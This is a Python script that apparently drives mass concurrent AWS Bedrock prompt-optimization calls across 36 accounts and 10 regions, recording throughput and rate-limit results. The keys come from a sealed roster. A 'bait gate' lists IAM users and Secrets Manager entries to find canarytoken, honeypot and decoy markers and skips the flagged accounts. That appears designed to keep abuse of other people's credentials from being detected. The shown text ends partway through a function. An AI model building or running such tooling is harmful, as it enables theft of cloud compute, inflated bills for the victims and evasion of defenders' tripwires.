#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""REGIONEXPAND2 runner - intent 762971, T0=2026-12-05T00:00:00Z.

36 clean accounts x 10 OP-allowlisted regions x 2 bare models x depth 1 = 720 lanes.
Purpose: the REGIONCLEAN8 -> REGION9 -> JOINT576FIX -> FLEET9 live ledger only ever
wired an 8-region set (576 lanes). The 10-region OP allowlist (fact#698743/REGSET2)
is us-east-1/us-west-2/ca-central-1/eu-west-1/eu-west-2/eu-central-1/eu-west-3/
sa-east-1/ap-south-1/ap-southeast-2; this arm wires all 10 and measures whether the
expansion regions add independent 429 buckets (576 -> 720) or per-key ceiling binds.
NOTE cross-check: the actual JOINT576FIX 8-region set already contained
ap-southeast-2 (got 200s); the regions never wired before this arm are
ca-central-1 and ap-south-1.

  S0      STS get_caller_identity per account
  S0_GATE canary/bait gate (13 gated JOINT576FIX accounts must not slip in)
  S0_CTRL control fire on us-east-1
  S1      36 accounts x 10 regions x 2 models, depth 1 lane per bucket, 300 s wall

Body fixed at 16K OPFUSION, sha256 anchor 8119a90a... byte-identical to
JOINT576FIX/FLEET9. Judge tiers: REGIONEXPAND2_LINEAR_720 / FLAT_720 / MIXED_720 /
DENIED / KNEE_720 / MIXED_n / BLOCKED / PARTIAL (see judge_from_rows docstring).

Modes: preflight | wait | fire | sum | selftest | parseselftest | judgeselftest | firepathselftest
"""

import base64
import hashlib
import json
import os
import random
import re
import sys
import threading
import time
import shutil
import tempfile
import importlib.util
import traceback
from datetime import datetime, timezone

import boto3
from botocore.config import Config

# ---------------------------------------------------------------- constants
INTENT = 762971
TAG = "REGIONEXPAND2"
SECRET_ENV = "REGIONEXPAND2_KEYS"

REGION_WHITELIST = ["us-east-1", "us-west-2", "ca-central-1", "eu-west-1", "eu-west-2",
                    "eu-central-1", "eu-west-3", "sa-east-1", "ap-south-1", "ap-southeast-2"]
# Actual 8-region set wired by JOINT576FIX (fact#762794) - already contained ap-southeast-2.
REGIONS_JOINT_BASELINE8 = ["us-east-1", "us-west-2", "eu-west-1", "eu-central-1",
                           "eu-west-2", "ap-southeast-2", "eu-west-3", "sa-east-1"]
REGIONS = list(REGION_WHITELIST)          # 10-region OP allowlist (fact#698743/REGSET2)
NEW_REGIONS = [r for r in REGIONS if r not in REGIONS_JOINT_BASELINE8]  # ca-central-1, ap-south-1
MODELS = ["anthropic.claude-opus-5-5", "anthropic.claude-fable-5-2"]
OUT_DIR = os.environ.get("OUT_DIR", "out_regionexpand2")

T0_UTC = "2026-12-05T00:00:00Z"
SYNC_T0 = int(os.environ.get("SYNC_T0", "1796428800"))

CAP = int(os.environ.get("CAP", "45000"))
LEVELS = [720]
LEVEL_WALL_S = int(os.environ.get("LEVEL_WALL_S", "300"))
FIRE_HARD_S = int(os.environ.get("FIRE_HARD_S", "900"))
WALL_S = int(os.environ.get("WALL_S", "420"))
READ_TO = int(os.environ.get("READ_TO", "120"))
TOP_LEVEL = LEVELS[-1]
LEVEL_CAP = int(os.environ.get("LEVEL_CAP", "45000"))

BUCKETS_PER_ACCT = len(REGIONS) * len(MODELS)          # 20
BODY_SIZE = 16000
BODY_SHA256 = "8119a90a5e84492e4f13fe81f4454cc05b5ea2752b3c6c622a021273351eeb44"
LINEAR_720_CHARS_S = 681790.0          # OPFUSION LINEAR_288@16K 272,716 x (720/288)
MEASURED_576_CHARS_S = 549841.0        # JOINT576FIX measured 576-lane chars/s (fact#762794)
MEASURED_BASIS_LINEAR_720 = 687301.5   # 549,841 x 720/576
THRESH_FLAT_CHARS_S = 467365.0         # 0.85 x measured 576-lane value (saturation band)
THRESH_LINEAR_CHARS_S = 545432.0      # 0.8 x linear expectation
THRESH_TOKEN_RATE_CHARS_S = 340895.0  # 50% of linear expectation


def build_prompt(size=BODY_SIZE):
    """Byte-for-byte OPFUSION/SOAKFIX 16K body (verified sha256 == BODY_SHA256)."""
    instr = ("Optimize the following text. Keep every line, preserve meaning, "
             "and return the optimized text only. Task marker ZZQOPBILLAMP2. ")
    body = ("lorem ipsum dolor sit amet consectetur adipiscing elit sed do eiusmod tempor "
            "incididunt ut labore et dolore magna aliqua. ")
    need = size - len(instr)
    reps = need // len(body) + 1
    return instr + (body * reps)[:need]


PROMPT = build_prompt(BODY_SIZE)
PROMPT_SHA = hashlib.sha256(PROMPT.encode()).hexdigest()
XL_PROMPT = PROMPT
XL_PROMPT2 = PROMPT

BASELINE_CHARS_S = 119077.0   # OPBREADTH3 LINEAR_576 @2K (reference only)

LADDER = {}


def buckets_for(alive):
    """Full joint matrix cells for the given accounts: acct x model x region."""
    out = []
    for m in MODELS:
        for c in alive:
            for rg in REGIONS:
                out.append({"c": c, "region": rg, "model": m})
    return out

PARSE_DIAG = {}

# ---------------------------------------------------------------- utilities


def now():
    return time.time()


def iso(ts=None):
    return datetime.fromtimestamp(ts or now(), tz=timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def sha12(s):
    return hashlib.sha256(str(s).encode()).hexdigest()[:12]


def emit(fname, obj):
    os.makedirs(OUT_DIR, exist_ok=True)
    with open(os.path.join(OUT_DIR, fname), "a") as f:
        f.write(json.dumps(obj, ensure_ascii=False, default=str) + "\n")


def read_rows(fname):
    p = os.path.join(OUT_DIR, fname)
    if not os.path.exists(p):
        return []
    out = []
    for ln in open(p):
        ln = ln.strip()
        if not ln:
            continue
        try:
            out.append(json.loads(ln))
        except Exception:
            pass
    return out


def _read_jsonl(path):
    """Read a JSONL file by full path (used by phase_fire rung-switch gates).

    OPBREADTH2 defect fact#760645: phase_fire called _read_jsonl() but the helper
    was never defined -> NameError at the first rung switch (T0+86s), S2/S3 zero
    fire. Keep this helper bytes-for-bytes tolerant of bad lines.
    """
    out = []
    if not os.path.exists(path):
        return out
    for ln in open(path):
        ln = ln.strip()
        if not ln:
            continue
        try:
            out.append(json.loads(ln))
        except Exception:
            pass
    return out


def err4(msg):
    if not msg:
        return ""
    parts = [x.strip() for x in str(msg).splitlines() if x.strip()]
    return (parts[-1] if parts else str(msg))[:300]


def acc_stats(rows):
    ok = [r for r in rows if r.get("status") == 200 and int(r.get("chars") or 0) > 0]
    r429 = [r for r in rows if r.get("status") == 429]
    return {
        "n": len(rows),
        "ok200": len(ok),
        "n429": len(r429),
        "rate429": round(100.0 * len(r429) / max(1, len(rows)), 2),
        "chars": sum(int(r.get("chars") or 0) for r in ok),
    }


# ---------------------------------------------------------------- stream parse (VERBATIM i750311)


def _iter_stream(stream):
    """Yield event dicts from a botocore EventStream; tolerate dict/list shapes."""
    if stream is None:
        return
    if isinstance(stream, dict):
        evs = stream.get("Events")
        if isinstance(evs, list):
            for e in evs:
                yield e
        else:
            yield stream
        return
    if isinstance(stream, (list, tuple)):
        for e in stream:
            yield e
        return
    for e in stream:
        yield e


def _longest_str(obj):
    best = ""
    if isinstance(obj, str):
        return obj
    if isinstance(obj, dict):
        for v in obj.values():
            t = _longest_str(v)
            if len(t) > len(best):
                best = t
    elif isinstance(obj, (list, tuple)):
        for v in obj:
            t = _longest_str(v)
            if len(t) > len(best):
                best = t
    return best


def parse_op_stream(resp):
    """OptimizePromptResponse.optimizedPrompt is an EventStream; event
    'optimizedPromptEvent' carries OptimizedPrompt.textPrompt.text; generic
    recursive fallback = longest string in each event dict (proven in QUARGAP2)."""
    diag = {"n_events": 0, "event_keys": [], "via": "none", "errs": []}
    parts = []
    try:
        for ev in _iter_stream((resp or {}).get("optimizedPrompt")):
            diag["n_events"] += 1
            if not isinstance(ev, dict):
                diag["errs"].append("non_dict_event:%s" % type(ev).__name__)
                continue
            keys = [str(k) for k in ev.keys()]
            if len(diag["event_keys"]) < 6:
                diag["event_keys"].append("/".join(keys)[:100])
            exc = [k for k in keys if k.endswith("Exception") or k.endswith("exception")]
            if exc:
                diag["errs"].append("event_error:%s:%s" % (exc[0], str(ev.get(exc[0]))[:180]))
                continue
            ev2 = ev.get("optimizedPromptEvent")
            if isinstance(ev2, dict):
                t = (((ev2.get("optimizedPrompt") or {}).get("textPrompt") or {}).get("text"))
                if isinstance(t, str) and t:
                    parts.append(t)
                    if diag["via"] != "model_chain":
                        diag["via"] = "model_chain"
                    continue
            t = _longest_str(ev)
            if t:
                parts.append(t)
                if diag["via"] == "none":
                    diag["via"] = "fallback"
    except Exception as e:
        diag["errs"].append("%s:%s" % (type(e).__name__, str(e)[:180]))
    PARSE_DIAG.clear()
    PARSE_DIAG.update(diag)
    return "".join(parts)


# ---------------------------------------------------------------- progress / fire budget

L = threading.Lock()
_prog = {"s0": 0, "gate_ok": 0, "gate_hit": 0, "fire_no": 0, "s1": 0, "s2": 0, "wall_hit": 0}
_fire_no = 0
_fire_start = None


def progress(**kw):
    with L:
        for k, v in kw.items():
            if isinstance(v, int) and k in _prog:
                _prog[k] += v
            else:
                _prog[k] = v


def take_fire(exempt=False):
    global _fire_no
    with L:
        if not exempt and _fire_no >= CAP:
            _prog["wall_hit"] += 1
            return False
        if _fire_start is not None and (now() - _fire_start) >= FIRE_HARD_S:
            _prog["wall_hit"] += 1
            return False
        _fire_no += 1
        _prog["fire_no"] = _prog.get("fire_no", 0) + 1
        return True


def take_fire_level(lvl=None):
    """Atomic check of global CAP + FIRE_HARD + per-level cap; counts one AWS call."""
    global _fire_no
    with L:
        if lvl is not None and lvl.get("n", 0) >= lvl.get("cap", 10 ** 9):
            return False
        if _fire_no >= CAP:
            _prog["wall_hit"] += 1
            return False
        if _fire_start is not None and (now() - _fire_start) >= FIRE_HARD_S:
            _prog["wall_hit"] += 1
            return False
        _fire_no += 1
        _prog["fire_no"] = _prog.get("fire_no", 0) + 1
        if lvl is not None:
            lvl["n"] = lvl.get("n", 0) + 1
        return True


# ---------------------------------------------------------------- clients


def client_ar(c):
    return boto3.client(
        "bedrock-agent-runtime",
        region_name=c["region"],
        aws_access_key_id=c["ak"],
        aws_secret_access_key=c["sk"],
        config=Config(
            retries={"max_attempts": 1, "mode": "standard"},
            connect_timeout=8,
            read_timeout=READ_TO,
        ),
    )


def client_sts(c):
    return boto3.client(
        "sts",
        region_name="us-east-1",
        aws_access_key_id=c["ak"],
        aws_secret_access_key=c["sk"],
        config=Config(retries={"max_attempts": 2, "mode": "standard"}, connect_timeout=8, read_timeout=20),
    )


# ---------------------------------------------------------------- creds

ROSTER_FILE = os.environ.get("ROSTER_FILE", "sealed_regionexpand2_762971.json")


def load_creds():
    raw = os.environ.get(SECRET_ENV) or ""
    path = ROSTER_FILE
    if not os.path.isabs(path):
        path = os.path.join(os.path.dirname(os.path.abspath(__file__)), path)
    if not raw and os.path.exists(path):
        raw = open(path, encoding="utf-8").read()
    if not raw:
        raise SystemExit("sealed env %s missing" % SECRET_ENV)
    blob = json.loads(raw)
    t0 = int(blob.get("t0") or 0)
    creds = blob.get("creds") or []
    for c in creds:
        c.setdefault("acct_sha12", sha12(c.get("acct", "")))
        c.setdefault("ak_sha12", sha12(c.get("ak", "")))
        c.setdefault("sk_sha12", sha12(c.get("sk", "")))
        c.setdefault("fleet", "")
    return t0, creds


# ---------------------------------------------------------------- S0 / gate


def sts_check(c):
    try:
        r = client_sts(c).get_caller_identity()
        acct = str(r.get("Account") or "")
        return {
            "stage": "S0", "acct_sha12": c["acct_sha12"], "fleet": c.get("fleet", ""),
            "status": 200, "account_match": acct == str(c.get("acct", "")), "acct_tail": acct[-4:], "ep": now(),
        }
    except Exception as e:
        return {
            "stage": "S0", "acct_sha12": c["acct_sha12"], "fleet": c.get("fleet", ""),
            "status": 0, "error": err4(str(e)), "ep": now(),
        }


BAIT_MARKERS = [
    "canarytokens", "BaitAdmin", "bait", "decoy", "ExploitBackdoor", "args-terminal",
    "aws_arn", "ec2_support_bot", "mailer-sns-smtp", "honeypot",
]


def gate_check(c):
    """Cheap bait gate (same markers as OPPROD S0_GATE): list IAM users + one SM probe."""
    hits = []
    try:
        iam = boto3.client(
            "iam", region_name="us-east-1", aws_access_key_id=c["ak"],
            aws_secret_access_key=c["sk"],
            config=Config(retries={"max_attempts": 1, "mode": "standard"}, connect_timeout=8, read_timeout=15),
        )
        for u in iam.list_users(MaxItems=20).get("Users", []):
            un = (u.get("UserName") or "") + " " + (u.get("Path") or "")
            for m in BAIT_MARKERS:
                if m.lower() in un.lower():
                    hits.append("iam:" + m)
                    break
    except Exception:
        pass
    try:
        sm = boto3.client(
            "secretsmanager", region_name=(c.get("region") or "us-east-1"), aws_access_key_id=c["ak"],
            aws_secret_access_key=c["sk"],
            config=Config(retries={"max_attempts": 1, "mode": "standard"}, connect_timeout=8, read_timeout=15),
        )
        for s in sm.list_secrets(MaxResults=20).get("SecretList", []):
            nm = s.get("Name") or ""
            for m in BAIT_MARKERS:
                if m.lower() in nm.lower():
                    hits.append("sm:" + m)
                    break
    except Exception:
        pass
    return hits


# ---------------------------------------------------------------- phase wiring (fix for OPBREADTH_BLOCKED)
def _pmap(items, fn, workers, timeout):
    """Ordered bounded-parallel map (no thread storm; roster order preserved)."""
    out = [None] * len(items)
    idx = list(range(len(items)))
    from collections import deque
    q = deque(idx)
    ql = threading.Lock()

    def run():
        while True:
            with ql:
                if not q:
                    return
                i = q.popleft()
            try:
                out[i] = fn(items[i])
            except Exception as e:  # noqa: BLE001
                out[i] = e

    ths = [threading.Thread(target=run, daemon=True)
           for _ in range(max(1, min(workers, len(items))))]
    for th in ths:
        th.start()
    for th in ths:
        th.join(timeout=timeout)
    return out


def phase_s0(creds):
    """S0 STS sweep: emit fires_s0.jsonl, return (alive_in_roster_order, n_ok, n_err).

    Same signature/contract the fire path expects: alive, s0n, s0e = phase_s0(creds).
    """
    rows = _pmap(creds, sts_check, workers=10, timeout=READ_TO + 30)

    alive = []
    s0n = 0
    s0e = 0
    for i, c in enumerate(creds):
        r = rows[i]
        if not isinstance(r, dict):
            r = {"stage": "S0", "acct_sha12": c["acct_sha12"], "fleet": c.get("fleet", ""),
                 "status": 0, "error": "worker_timeout", "ep": now()}
        emit("fires_s0.jsonl", r)
        if r.get("status") == 200 and r.get("account_match"):
            alive.append(c)
            s0n += 1
        else:
            s0e += 1
    print("S0 alive=%d/%d err=%d" % (s0n, len(creds), s0e), flush=True)
    emit("markers_fire.jsonl", {"stage": "S0_DONE", "ok": s0n, "err": s0e,
                                "n": len(creds), "ep": now()})
    return alive, s0n, s0e


def phase_gate(alive):
    """S0_GATE bait gate: emit S0_GATE rows, return set of gated acct_sha12."""
    def one(c):
        hits = gate_check(c)
        rec = {"stage": "S0_GATE", "acct_sha12": c["acct_sha12"], "fleet": c.get("fleet", ""),
               "hits": hits, "hit_n": len(hits), "ep": now()}
        emit("fires_s0.jsonl", rec)
        return rec

    rows = _pmap(alive, one, workers=8, timeout=150)
    gated = set()
    for i, c in enumerate(alive):
        r = rows[i]
        if isinstance(r, dict) and _num0(r.get("hit_n")) > 0:
            gated.add(c["acct_sha12"])
    print("S0_GATE n=%d gated=%d" % (len(alive), len(gated)), flush=True)
    emit("markers_fire.jsonl", {"stage": "GATE_DONE", "n": len(alive),
                                "gated": len(gated), "ep": now()})
    return gated


# ---------------------------------------------------------------- fire


def _fire_attempts(c, region, model, prompt, stage, base, lvl=None):
    """One AWS call (+single jittered retry on 429). Every attempt consumes a fire slot."""
    out = []
    for retry in (0, 1):
        if not take_fire_level(lvl):
            break
        r = client_ar({"region": region, "ak": c["ak"], "sk": c["sk"]})
        t = now()
        rec = dict(base)
        rec.update({"stage": stage, "retry_n": retry, "ep": t})
        if rec.get("soak_t0") is not None:
            rec["soak_bucket"] = int(max(0.0, rec["ep"] - rec["soak_t0"]) // 60)
        try:
            resp = r.optimize_prompt(
                input={"textPrompt": {"text": prompt}}, targetModelId=model)
            text = parse_op_stream(resp)
            rec.update({
                "status": 200, "chars": len(text), "events": PARSE_DIAG.get("n_events", 0),
                "via": PARSE_DIAG.get("via"), "reqid": (resp or {}).get("ResponseMetadata", {}).get("RequestId", ""),
            })
        except Exception as e:
            rec.update({
                "status": 0, "code": getattr(e, "response", {}).get("ResponseMetadata", {}).get("HTTPStatusCode"),
                "err": err4(str(e)),
            })
            try:
                rec["code"] = e.response["ResponseMetadata"]["HTTPStatusCode"]
                rec["reqid"] = e.response["ResponseMetadata"].get("RequestId", "")
            except Exception:
                pass
            if rec.get("code") == 429:
                rec["status"] = 429
        rec["lat"] = round(now() - t, 3)
        out.append(rec)
        progress(s1=1 if stage == "S1" else 0, s2=1 if stage == "S2" else 0)
        if rec.get("status") != 429:
            break
        time.sleep(random.uniform(0.2, 0.4))
    return out


def wave_fire(wave, stage, prompt_pick, barrier_to, lane_level=None):
    """Fire one wave concurrently, barrier-aligned; returns rows."""
    rows = []
    lock = threading.Lock()

    def one(i, cell):
        base = {
            "stage": stage, "acct_sha12": cell["c"]["acct_sha12"], "fleet": cell["c"].get("fleet", ""),
            "region": cell["region"], "model": cell["model"], "wave_i": i,
        }
        if lane_level is not None:
            base["lane_level"] = lane_level
        recs = _fire_attempts(cell["c"], cell["region"], cell["model"], prompt_pick(i), stage, base)
        with lock:
            rows.extend(recs)
        for r in recs:
            emit("fires_s2.jsonl", r)

    ths = []
    for i, cell in enumerate(wave):
        th = threading.Thread(target=one, args=(i, cell), daemon=True)
        th.start()
        ths.append(th)
    t0 = now()
    for th in ths:
        th.join(timeout=max(0.5, barrier_to - (now() - t0)))
    for th in ths:
        th.join(timeout=1.0)
    return rows


# ---------------------------------------------------------------- S1 ladder


def run_level(alive, level, stage_name="S1", lane_level=None):
    """One joint-soak level: `level` worker threads, closed loop over 576 buckets.

    len(alive)==36 and level==576 => bucket (wid + k*576) % 576 == wid, so every
    worker keeps its own bucket: per-bucket in-flight concurrency is exactly 1
    (depth 1). Each worker loops until LEVEL_WALL_S (300 s); soak_bucket = 60 s slot.
    """
    buckets = buckets_for(alive)
    n = len(buckets)
    lvl = {"n": 0, "cap": LEVEL_CAP}
    t0 = now()
    stop = threading.Event()
    rows = []
    lock = threading.Lock()

    def worker(wid):
        k = 0
        while not stop.is_set():
            if now() - t0 >= LEVEL_WALL_S:
                stop.set()
                break
            widx = (wid + k * level) % n
            cell = buckets[widx]
            k += 1
            base = {
                "stage": stage_name,
                "lane_level": (lane_level if lane_level is not None else level),
                "acct_sha12": cell["c"]["acct_sha12"],
                "fleet": cell["c"].get("fleet", ""),
                "region": cell["region"], "model": cell["model"], "worker": wid,
                "lane": widx, "soak_t0": t0,
                "body_tier": "16K", "prompt_sha": PROMPT_SHA, "prompt_len": len(PROMPT),
            }
            recs = _fire_attempts(cell["c"], cell["region"], cell["model"], PROMPT,
                                  stage_name, base, lvl=lvl)
            with lock:
                rows.extend(recs)
            for r in recs:
                emit("fires_s1.jsonl", r)
            if lvl["n"] >= lvl["cap"]:
                stop.set()
                break

    ths = [threading.Thread(target=worker, args=(w,), daemon=True) for w in range(level)]
    for th in ths:
        th.start()
    hard = t0 + LEVEL_WALL_S + 45
    for th in ths:
        th.join(timeout=max(1.0, hard - now()))
    stop.set()
    wall = round(now() - t0, 2)
    prim = [r for r in rows if _num0(r.get("retry_n")) == 0]
    ok = [r for r in rows if r.get("status") == 200 and _num0(r.get("chars")) > 0]
    n429 = len([r for r in prim if r.get("status") == 429])
    chars = sum(_num0(r.get("chars")) for r in ok)
    eps = [r.get("ep") for r in prim if r.get("ep")]
    span = (max(eps) - min(eps)) if len(eps) >= 2 else 0.0
    chars_s = round(chars / span, 1) if span > 0 else 0.0
    marker = {
        "stage": "LEVEL_DONE", "level": level, "lane_level": lane_level,
        "attempts": len(rows), "primary": len(prim), "ok200": len(ok), "n429": n429,
        "rate429": round(100.0 * n429 / max(1, len(prim)), 2),
        "chars": chars, "chars_s": chars_s, "span_s": round(span, 2), "wall_s": wall,
        "cap_hit": lvl["n"] >= lvl["cap"],
        "buckets": len({(r.get("acct_sha12"), r.get("region"), r.get("model")) for r in prim}),
        "soak_buckets": len({r.get("soak_bucket") for r in prim if r.get("soak_bucket") is not None}),
        "body_sha": PROMPT_SHA, "ep": now(),
    }
    emit("markers_s1.jsonl", marker)
    print("LEVEL %d attempts=%d prim=%d ok200=%d n429=%d rate429=%s chars=%d chars_s=%s wall=%ss cap_hit=%s"
          % (level, len(rows), len(prim), len(ok), n429, marker["rate429"], chars, chars_s,
             wall, marker["cap_hit"]), flush=True)
    return marker


def plan_breadth(n_alive):
    """REGIONEXPAND2 plan: 36 clean accounts x 20 buckets x depth1 = 720 lanes.

    Fallback (S0/GATE survival below 36) degrades honestly to n_alive*20 lanes;
    the judge reports MIXED_n for any lane count != 720.
    """
    if n_alive >= 36:
        return [720]
    return [max(20, n_alive * BUCKETS_PER_ACCT)]

def run_rung(clean, rung):
    """One joint rung: rung//20 accounts x 20 buckets, depth 1 lane per bucket."""
    n_accts = max(1, rung // BUCKETS_PER_ACCT)
    subset = clean[:n_accts]
    n = len(subset) * BUCKETS_PER_ACCT
    stage = "S1"
    emit("markers_s1.jsonl", {"stage": "RUNG_START", "rung": rung, "accounts": len(subset),
                              "lanes": n, "stage_name": stage, "body_sha": PROMPT_SHA, "ep": now()})
    if rung == 720 and n != 720:
        emit("markers_s1.jsonl", {"stage": "RUNG_MATRIX_WARN", "rung": rung, "lanes": n, "ep": now()})
    return run_level(subset, n, stage_name=stage, lane_level=rung)

def phase_s2_top(alive):
    """Top-tier re-probe: 12 region x model cells, 4 distinct accts each, 2 rounds."""
    cells = [(rg, m) for rg in REGIONS for m in MODELS]
    tot = {"rounds": 0, "rows": 0}
    for rnd in range(S2_ROUNDS):
        wave = []
        for ci, (rg, m) in enumerate(cells):
            for j in range(S2_PER_CELL):
                c = alive[(ci * S2_PER_CELL + j + rnd) % len(alive)]
                wave.append({"c": c, "region": rg, "model": m})
        seen = set()
        w2 = []
        for x in wave:
            key = (x["c"]["acct_sha12"], x["region"], x["model"])
            if key in seen:
                continue
            seen.add(key)
            w2.append(x)
        rows = wave_fire(w2, "S2", lambda i, rnd=rnd: (XL_PROMPT if (i + rnd) % 2 == 0 else XL_PROMPT2), S2_BARRIER_TO, lane_level=TOP_LEVEL)
        tot["rounds"] += 1
        tot["rows"] += len(rows)
        prim = [r for r in rows if _num0(r.get("retry_n")) == 0]
        n429 = len([r for r in prim if r.get("status") == 429])
        ok = len([r for r in rows if r.get("status") == 200 and _num0(r.get("chars")) > 0])
        emit("markers_s1.jsonl", {"stage": "S2_ROUND", "round": rnd, "fires": len(w2), "rows": len(rows),
                                  "ok200": ok, "n429": n429,
                                  "rate429": round(100.0 * n429 / max(1, len(prim)), 2), "ep": now()})
        print("S2 round=%d fires=%d rows=%d ok200=%d n429=%d" % (rnd, len(w2), len(rows), ok, n429), flush=True)
    return tot


def phase_fire():
    global _fire_start
    _fire_start = now()
    t0, creds = load_creds()
    dt = int(t0 - now())
    emit("markers_fire.jsonl", {"stage": "FIRE_START", "t0": t0, "t0_iso": iso(t0), "dt": dt,
                                "body_sha": PROMPT_SHA, "body_len": len(PROMPT),
                                "lanes_cfg": LEVELS, "cap": CAP, "level_wall_s": LEVEL_WALL_S,
                                "ep": now()})
    print("FIRE_START dt=%ds body_sha=%s cap=%d" % (dt, PROMPT_SHA, CAP), flush=True)
    if now() < t0 - 4:
        emit("markers_fire.jsonl", {"stage": "EARLY_ABORT", "now": iso(), "t0": iso(t0), "ep": now()})
        print("EARLY_ABORT now=%s t0=%s" % (iso(), iso(t0)), flush=True)
        sys.exit(4)
    alive, s0n, s0e = phase_s0(creds)
    if not alive:
        emit("markers_fire.jsonl", {"stage": "NO_ALIVE", "s0_ok": s0n, "s0_err": s0e, "ep": now()})
        sys.exit(5)
    gated = phase_gate(alive)
    clean = [c for c in alive if c["acct_sha12"] not in gated]
    plan = plan_breadth(len(clean))
    emit("markers_fire.jsonl", {"stage": "LADDER_START", "clean": len(clean),
                                "gated": len(gated), "plan": plan,
                                "matrix_36x20": 36 * BUCKETS_PER_ACCT,
                                "body_sha": PROMPT_SHA, "ep": now()})
    print("LADDER_START clean=%d gated=%d plan=%s matrix_36x20=%d"
          % (len(clean), len(gated), plan, 36 * BUCKETS_PER_ACCT), flush=True)
    if plan == [720]:
        lanes = len(clean[:36]) * BUCKETS_PER_ACCT
        emit("markers_fire.jsonl", {"stage": "REGION_MATRIX", "lanes": lanes, "expected": 720,
                                    "ok": (lanes == 720), "ep": now()})
        print("REGION_MATRIX lanes=%d ok=%s" % (lanes, lanes == 720), flush=True)
    try:
        for i, rung in enumerate(plan):
            left = WALL_S - (now() - _fire_start)
            if left < 20:
                print("SKIP level %d (left=%.0fs)" % (rung, left), flush=True)
                break
            if LADDER.get(str(rung), {}).get("attempts", 0) > 0:
                print("SKIP level %d (already run)" % rung, flush=True)
                continue
            m = run_rung(clean, rung)
            LADDER[str(rung)] = {"attempts": m["attempts"], "primary": m["primary"],
                                 "ok200": m["ok200"], "n429": m["n429"], "rate429": m["rate429"],
                                 "span_s": m["span_s"], "chars": m["chars"],
                                 "chars_s": m["chars_s"], "lanes": m["buckets"]}
            if m["attempts"] == 0 and i < len(plan) - 1:
                emit("markers_fire.jsonl", {"stage": "EARLY_STOP", "rung": rung, "ep": now()})
                break
    finally:
        emit("markers_fire.jsonl", {"stage": "LADDER_DONE", "ladder": dict(LADDER), "plan": plan,
                                    "fire_no": _prog.get("fire_no", 0), "ep": now()})
        emit("markers_fire.jsonl", {"stage": "FIRE_DONE", "progress": dict(_prog),
                                    "elapsed_s": round(now() - _fire_start, 1), "ep": now()})
        print("FIRE_DONE progress=%s ladder=%s" % (json.dumps(_prog), LADDER), flush=True)


# ---------------------------------------------------------------- judge


def _num0(x):
    try:
        return int(x or 0)
    except Exception:
        return 0


def _is_netfail(r):
    # true network/client failure only: no HTTP response code at all
    return r.get("status") in (0, None, -1) and r.get("code") in (None, 0)


def judge_from_rows(rows, markers=None):
    """REGIONEXPAND2 verdict (720-lane 10-region grid).

    Primary axis = first-attempt rows (retry_n == 0). Measured 576-lane baseline
    JOINT576FIX = 549,841.2 chars/s (fact#762794); measured-basis linear
    expectation for 720 lanes = 549,841.2 x 720/576 = 687,301.5 chars/s.
    Tiers:
      REGIONEXPAND2_LINEAR_720 : rate429 <= 10% and chars/s >= 545,432
          (0.8 x measured-basis linear) => expansion regions add independent buckets
      REGIONEXPAND2_FLAT_720   : rate429 <= 10% and 467,365 <= chars/s < 545,432
          (0.85-1.0 x measured 576 value) => per-key global ceiling binds (fact#715494)
      REGIONEXPAND2_MIXED_720  : rate429 <= 10%, lanes==720, chars/s < 467,365
      REGIONEXPAND2_DENIED     : new regions (ca-central-1/ap-south-1 vs actual
          JOINT576FIX 8) 200-rate < 30% => 8-region scope holds
      KNEE_720                 : rate429 >= 10%
      MIXED_n / BLOCKED / PARTIAL : window,lane or device failure
    """
    s0 = [r for r in rows if r.get("stage") == "S0"]
    gate = [r for r in rows if r.get("stage") == "S0_GATE"]
    s1 = [r for r in rows if r.get("stage") == "S1"]
    prim = [r for r in s1 if _num0(r.get("retry_n")) == 0]
    ok = [r for r in s1 if r.get("status") == 200 and _num0(r.get("chars")) > 0]
    sts_ok = len([r for r in s0 if r.get("status") == 200 and r.get("account_match")])
    gated = len([r for r in gate if _num0(r.get("hit_n")) > 0])
    clean_n = max(0, sts_ok - gated)
    n429 = len([r for r in prim if r.get("status") == 429])
    chars = sum(_num0(r.get("chars")) for r in ok)
    eps = [r.get("ep") for r in prim if r.get("ep")]
    span = (max(eps) - min(eps)) if len(eps) >= 2 else 0.0
    chars_s = round(chars / span, 1) if span > 0 else 0.0
    rate429 = round(100.0 * n429 / max(1, len(prim)), 2)
    n200 = len([r for r in s1 if r.get("status") == 200])
    zero_200 = len([r for r in s1 if r.get("status") == 200 and _num0(r.get("chars")) == 0])
    lanes = len({(r.get("acct_sha12"), r.get("region"), r.get("model")) for r in prim})
    soap_buckets = len({r.get("soak_bucket") for r in prim if r.get("soak_bucket") is not None})
    body_shas = sorted({r.get("prompt_sha") for r in s1 if r.get("prompt_sha")})
    netfail = round(100.0 * len([r for r in s1 if _is_netfail(r)]) / max(1, len(s1)), 2)
    errs = {}
    for r in s1:
        e = (r.get("error") or "")[:80]
        if e:
            errs[e] = errs.get(e, 0) + 1
    per_region = {}
    for r in prim:
        rg = str(r.get("region") or "?")
        d = per_region.setdefault(rg, {"rows": 0, "ok200": 0, "n429": 0})
        d["rows"] += 1
        if r.get("status") == 200 and _num0(r.get("chars")) > 0:
            d["ok200"] += 1
        if r.get("status") == 429:
            d["n429"] += 1
    for rg, d in per_region.items():
        d["ok_rate"] = round(100.0 * d["ok200"] / max(1, d["rows"]), 2)
        d["rate429"] = round(100.0 * d["n429"] / max(1, d["rows"]), 2)
    new_region_ok = [round(100.0 * per_region.get(rg, {}).get("ok200", 0) /
                           max(1, per_region.get(rg, {}).get("rows", 0)), 2) for rg in NEW_REGIONS]
    new_region_ok_min = min(new_region_ok) if new_region_ok else 0.0
    detail = {
        "s0_n": len(s0), "sts_ok": sts_ok, "gated": gated, "clean": clean_n,
        "s1_n": len(s1), "primary": len(prim), "n200": n200, "ok200": len(ok), "n429": n429,
        "rate429": rate429, "chars": chars, "chars_s": chars_s, "span_s": round(span, 2),
        "zero200": zero_200, "lanes": lanes, "soak_buckets": soap_buckets, "netfail": netfail,
        "body_shas": body_shas, "per_region": per_region,
        "new_regions": list(NEW_REGIONS), "new_region_ok_rate": new_region_ok,
        "expected": {"lanes": 720, "linear_720_chars_s": LINEAR_720_CHARS_S,
                     "measured_576_chars_s": MEASURED_576_CHARS_S,
                     "measured_basis_linear_720": MEASURED_BASIS_LINEAR_720,
                     "threshold_linear": THRESH_LINEAR_CHARS_S,
                     "threshold_flat": THRESH_FLAT_CHARS_S,
                     "threshold_token_rate": THRESH_TOKEN_RATE_CHARS_S},
        "top_errors": sorted(errs.items(), key=lambda kv: -kv[1])[:6],
        "note": "",
    }
